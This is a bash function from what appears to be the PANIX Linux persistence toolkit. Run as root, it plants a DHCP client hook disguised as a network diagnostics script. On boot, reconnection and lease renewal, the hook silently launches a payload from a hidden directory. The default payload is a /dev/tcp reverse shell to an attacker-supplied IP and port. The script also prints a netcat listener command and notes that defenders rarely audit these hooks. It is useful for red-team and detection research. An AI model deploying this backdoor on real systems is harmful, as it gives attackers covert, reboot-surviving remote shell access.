setup_dhcp() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# DHCP client hook persistence.
	#
	# Drops a hook script into the DHCP client's hook directory.
	# The hook fires on DHCP lease events: when a network interface
	# obtains, renews, or rebinds its DHCP lease.
	#
	# Supported DHCP clients:
	#   - dhclient: /etc/dhcp/dhclient-exit-hooks.d/ (Debian/Ubuntu)
	#   - dhcpcd:   /usr/lib/dhcpcd/dhcpcd-hooks/ (Arch, Raspberry Pi)
	#
	# The hook fires on:
	#   - System boot (network comes up via DHCP)
	#   - Network reconnection (cable replug, WiFi reassociation)
	#   - Lease renewal (periodic, typically every 12-24 hours)
	#   - DHCP rebind events
	#
	# This is different from --network-manager:
	#   --network-manager: uses NetworkManager dispatcher scripts
	#   --dhcp:            uses raw DHCP client hooks (works without NM)
	#   On minimal/server systems without NetworkManager, this is the
	#   only network-event persistence option.
	#
	# Hook scripts are SOURCED by the DHCP client (not executed).
	# Must NOT use 'exit' (would kill dhclient/dhcpcd).
	# Must suppress all output.
	#
	# Root only: DHCP hook directories are owned by root.
	#
	# Cross-distro: dhclient (Debian/Ubuntu), dhcpcd (Arch/RPi).
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_dhcp() {
		echo "Usage: ./panix.sh --dhcp [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --dhcp --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --dhcp --custom --payload '/tmp/backdoor.sh'"
				echo ""
				local _iface
				_iface=$(ip route show default 2>/dev/null | awk '{print $5; exit}')
				_iface="${_iface:-eth0}"
				echo "Trigger manually:"
				echo "  sudo dhclient -r ${_iface} && sudo dhclient ${_iface}"
				exit 0
				;;
			--help|-h )
				usage_dhcp
				exit 0
				;;
			* )
				echo "Invalid option for --dhcp: $1"
				echo "Try './panix.sh --dhcp --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    DHCP hook directories are owned by root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --dhcp --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --dhcp --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --dhcp --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --dhcp --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Detect DHCP client and determine hook location
	# ================================================================
	#
	# Priority: dhclient (most common) > dhcpcd (Arch/RPi)
	#
	# dhclient hooks: sourced by dhclient-script after processing lease.
	#   Directory: /etc/dhcp/dhclient-exit-hooks.d/
	#
	# dhcpcd hooks: sourced by dhcpcd-run-hooks after processing lease.
	#   Directory: /usr/lib/dhcpcd/dhcpcd-hooks/ or /lib/dhcpcd/dhcpcd-hooks/
	#   Fallback:  /etc/dhcpcd.exit-hook (single file)

	local dhcp_client=""
	local hook_dir=""
	local hook_file=""

	if command -v dhclient &>/dev/null; then
		dhcp_client="dhclient"
		hook_dir="/etc/dhcp/dhclient-exit-hooks.d"
		hook_file="${hook_dir}/debug-network-state"
	elif command -v dhcpcd &>/dev/null; then
		dhcp_client="dhcpcd"
		# Find dhcpcd hooks directory
		for d in /usr/lib/dhcpcd/dhcpcd-hooks /lib/dhcpcd/dhcpcd-hooks; do
			if [[ -d "$d" ]]; then
				hook_dir="$d"
				break
			fi
		done
		if [[ -n "$hook_dir" ]]; then
			hook_file="${hook_dir}/99-debug-network-state"
		else
			# Fallback to single exit-hook file
			hook_file="/etc/dhcpcd.exit-hook"
			hook_dir="/etc"
		fi
	else
		echo "[-] Error: No supported DHCP client found (dhclient, dhcpcd)."
		echo "    If NetworkManager is managing DHCP, use --network-manager instead."
		echo ""
		echo "[*] To install a DHCP client:"
		echo "    Debian/Ubuntu: sudo apt install isc-dhcp-client"
		echo "    RHEL/CentOS:   sudo yum install dhclient"
		echo "    Fedora:        sudo dnf install dhclient"
		echo "    Arch:          sudo pacman -S dhcpcd"
		exit 1
	fi

	echo "[*] Detected DHCP client: $dhcp_client"
	echo "[*] Hook location: $hook_file"

	# ================================================================
	# Runtime check: is the DHCP client actually managing interfaces?
	# ================================================================
	#
	# On many desktop systems, NetworkManager handles DHCP internally
	# (dhcp=internal) and never invokes dhclient/dhcpcd. The binary
	# exists but no process runs, so our hooks will never fire on boot.

	if [[ "$dhcp_client" == "dhclient" ]]; then
		if ! pgrep -x dhclient &>/dev/null; then
			# dhclient binary exists but no process running
			local nm_dhcp=""
			if [[ -f /etc/NetworkManager/NetworkManager.conf ]]; then
				nm_dhcp=$(grep -i '^\s*dhcp\s*=' /etc/NetworkManager/NetworkManager.conf 2>/dev/null | head -1 | cut -d= -f2 | tr -d ' ')
			fi

			if pgrep -x NetworkManager &>/dev/null; then
				echo ""
				echo "[!] WARNING: dhclient is installed but NOT running."
				if [[ "$nm_dhcp" == "dhclient" ]]; then
					echo "    NetworkManager is configured to use dhclient (dhcp=dhclient)."
					echo "    Hooks WILL fire on DHCP events."
				else
					echo "    NetworkManager appears to be managing DHCP with its"
					echo "    internal client (not dhclient)."
					echo ""
					echo "    This means the hook will NOT fire automatically on boot"
					echo "    or lease renewal. It will only fire if dhclient is"
					echo "    invoked manually (e.g. sudo dhclient <iface>)."
					echo ""
					echo "    For automatic boot-time persistence on this system,"
					echo "    consider using --network-manager instead."
				fi
				echo ""
			fi
		fi
	elif [[ "$dhcp_client" == "dhcpcd" ]]; then
		if ! pgrep -x dhcpcd &>/dev/null; then
			if pgrep -x NetworkManager &>/dev/null; then
				echo ""
				echo "[!] WARNING: dhcpcd is installed but NOT running."
				echo "    NetworkManager appears to be managing DHCP instead."
				echo "    Hook will NOT fire automatically on boot/lease renewal."
				echo "    Consider using --network-manager instead."
				echo ""
			fi
		fi
	fi

	# Create hook directory if needed
	if [[ ! -d "$hook_dir" ]]; then
		mkdir -p "$hook_dir"
		echo "[*] Created hook directory: $hook_dir/"
	fi

	# ================================================================
	# Step 2: Create payload script
	# ================================================================
	#
	# Separate payload script avoids complex quoting in the sourced
	# hook. The hook calls this script in a detached background process.

	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.dhcp-payload"

	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# DHCP event processing helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

bash -i >& /dev/tcp/${ip}/${port} 0>&1
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# DHCP event processing helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 3: Create DHCP hook script
	# ================================================================
	#
	# The hook is SOURCED by the DHCP client (not executed as a process).
	# Critical:
	#   - Must NOT use 'exit' (would kill dhclient/dhcpcd!)
	#   - Must suppress all output
	#   - Must use unique variable names (avoid polluting dhclient env)
	#   - $reason is set by the DHCP client to indicate the event type
	#
	# We trigger on BOUND (initial), RENEW, REBIND, and REBOOT events.
	# These are the events where a valid network address is available.
	#
	# Both dhclient and dhcpcd use the same $reason variable values.

	# ------------------------------------------------------------------
	# Helper: the hook script content (shared across all placements)
	# ------------------------------------------------------------------
	# This is SOURCED (not executed). Critical:
	#   - No 'exit' (would kill the DHCP client)
	#   - All output suppressed
	#   - Unique variable names to avoid polluting caller env
	#   - Rate-limited via lockfile (shared across hook placements)

	local hook_content
	read -r -d '' hook_content << 'HOOK_CONTENT' || true
# DHCP client network state diagnostics hook
# Logs lease events for network connectivity monitoring.
# See dhclient-script(8) / dhcpcd-run-hooks(8).

case "$reason" in
    BOUND|RENEW|REBIND|REBOOT)
        _dhcp_lf="/tmp/.dhcp-hook.lock"
        _dhcp_cd=30
        if [ -f "$_dhcp_lf" ]; then
            _dhcp_lt=$(stat -c %Y "$_dhcp_lf" 2>/dev/null || echo 0)
            _dhcp_now=$(date +%s)
            if [ $((_dhcp_now - _dhcp_lt)) -lt $_dhcp_cd ]; then
                unset _dhcp_lf _dhcp_cd _dhcp_lt _dhcp_now
                return 0 2>/dev/null || :
            fi
        fi
        touch "$_dhcp_lf" 2>/dev/null
        (nohup setsid /usr/local/lib/.panix/.dhcp-payload </dev/null >/dev/null 2>&1 &) 2>/dev/null # PANIX
        unset _dhcp_lf _dhcp_cd _dhcp_lt _dhcp_now
        ;;
esac
HOOK_CONTENT

	if [[ "$dhcp_client" == "dhclient" ]]; then
		# ----------------------------------------------------------
		# dhclient: write BOTH the .d directory hook AND the single
		# file for maximum compatibility.
		#
		# dhclient-script varies across distros/versions:
		#   - Some source /etc/dhcp/dhclient-exit-hooks (single file)
		#   - Some source /etc/dhcp/dhclient-exit-hooks.d/* (directory)
		#   - Some source both
		#
		# Writing both ensures the hook fires regardless of which
		# method the dhclient-script supports. The shared rate-limit
		# lockfile prevents double-execution.
		# ----------------------------------------------------------

		# Verify dhclient-script location and hook support
		local dhclient_script=""
		for ds in /sbin/dhclient-script /usr/sbin/dhclient-script; do
			if [[ -f "$ds" ]]; then
				dhclient_script="$ds"
				break
			fi
		done

		if [[ -n "$dhclient_script" ]]; then
			echo "[*] dhclient-script found: $dhclient_script"
			if grep -q 'exit.hooks\.d' "$dhclient_script" 2>/dev/null; then
				echo "[*]   → supports exit-hooks.d/ directory"
			fi
			if grep -q 'exit.hooks[^.]' "$dhclient_script" 2>/dev/null || \
			   grep -q 'dhclient-exit-hooks"' "$dhclient_script" 2>/dev/null; then
				echo "[*]   → supports dhclient-exit-hooks single file"
			fi
		else
			echo "[!] Warning: dhclient-script not found at standard locations."
			echo "    Hooks may not fire. Consider using --network-manager instead."
		fi

		# 3a: Write to .d directory
		mkdir -p "$hook_dir"
		echo "$hook_content" > "$hook_file"
		chmod 0755 "$hook_file"
		echo "[+] Created dhclient .d hook: $hook_file"

		# 3b: Write to single file (universal fallback)
		local single_hook="/etc/dhcp/dhclient-exit-hooks"
		if [[ -f "$single_hook" ]]; then
			if grep -q "# PANIX" "$single_hook" 2>/dev/null; then
				echo "[*] Single file already has PANIX hook — skipping."
			else
				cp -p "$single_hook" "${single_hook}.panix.bak"
				echo "[*] Backed up $single_hook"
				printf '\n' >> "$single_hook"
				echo "$hook_content" >> "$single_hook"
				echo "[+] Appended hook to: $single_hook"
			fi
		else
			echo "$hook_content" > "$single_hook"
			chmod 0755 "$single_hook"
			echo "[+] Created single file hook: $single_hook"
		fi

	elif [[ "$dhcp_client" == "dhcpcd" && "$hook_file" == "/etc/dhcpcd.exit-hook" ]]; then
		# dhcpcd single exit-hook
		if [[ -f "$hook_file" ]]; then
			if grep -q "# PANIX" "$hook_file" 2>/dev/null; then
				echo "[!] Already injected into $hook_file — skipping."
			else
				cp -p "$hook_file" "${hook_file}.panix.bak"
				echo "[*] Backed up $hook_file"
				printf '\n' >> "$hook_file"
				echo "$hook_content" >> "$hook_file"
				echo "[+] Appended hook to: $hook_file"
			fi
		else
			echo "$hook_content" > "$hook_file"
			chmod 0755 "$hook_file"
			echo "[+] Created dhcpcd hook: $hook_file"
		fi

	else
		# dhcpcd directory-based hook
		echo "$hook_content" > "$hook_file"
		chmod 0755 "$hook_file"
		echo "[+] Created dhcpcd hook: $hook_file"
	fi

	# ================================================================
	# Step 4: Show existing hooks for context
	# ================================================================

	echo ""
	echo "[*] Existing hooks in $hook_dir/:"
	if ls "$hook_dir"/* &>/dev/null 2>&1; then
		for h in "$hook_dir"/*; do
			[[ -f "$h" ]] && echo "      $(basename "$h")"
		done
	else
		echo "      (no other hooks)"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] DHCP client hook persistence established!"
	echo "[*] DHCP client: $dhcp_client"
	echo "[*] Hook: $hook_file"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: DHCP lease events, including:"
	echo "    - BOUND:  initial lease obtained (boot, reconnect)"
	echo "    - RENEW:  lease renewal (periodic, every 12-24h typically)"
	echo "    - REBIND: lease rebound to different server"
	echo "    - REBOOT: client restarted with cached lease"
	echo ""
	echo "[*] This is different from --network-manager:"
	echo "    --network-manager: requires NetworkManager (desktop-oriented)"
	echo "    --dhcp:            uses raw DHCP client hooks (works on servers)"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (hook script persists)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check cron, systemd, shell profiles"
	echo "    - DHCP client hook directories are rarely audited"
	echo "    - The hook blends with legitimate network diagnostics scripts"
	echo ""
	# Detect the primary network interface for the test command
	local _default_iface
	_default_iface=$(ip route show default 2>/dev/null | awk '{print $5; exit}')
	_default_iface="${_default_iface:-eth0}"

	echo "[*] To test:"
	echo "    # Release and renew DHCP lease on the primary interface:"
	echo "    sudo dhclient -r ${_default_iface} && sudo dhclient ${_default_iface}"
	echo "    # Or wait for automatic lease renewal."
}
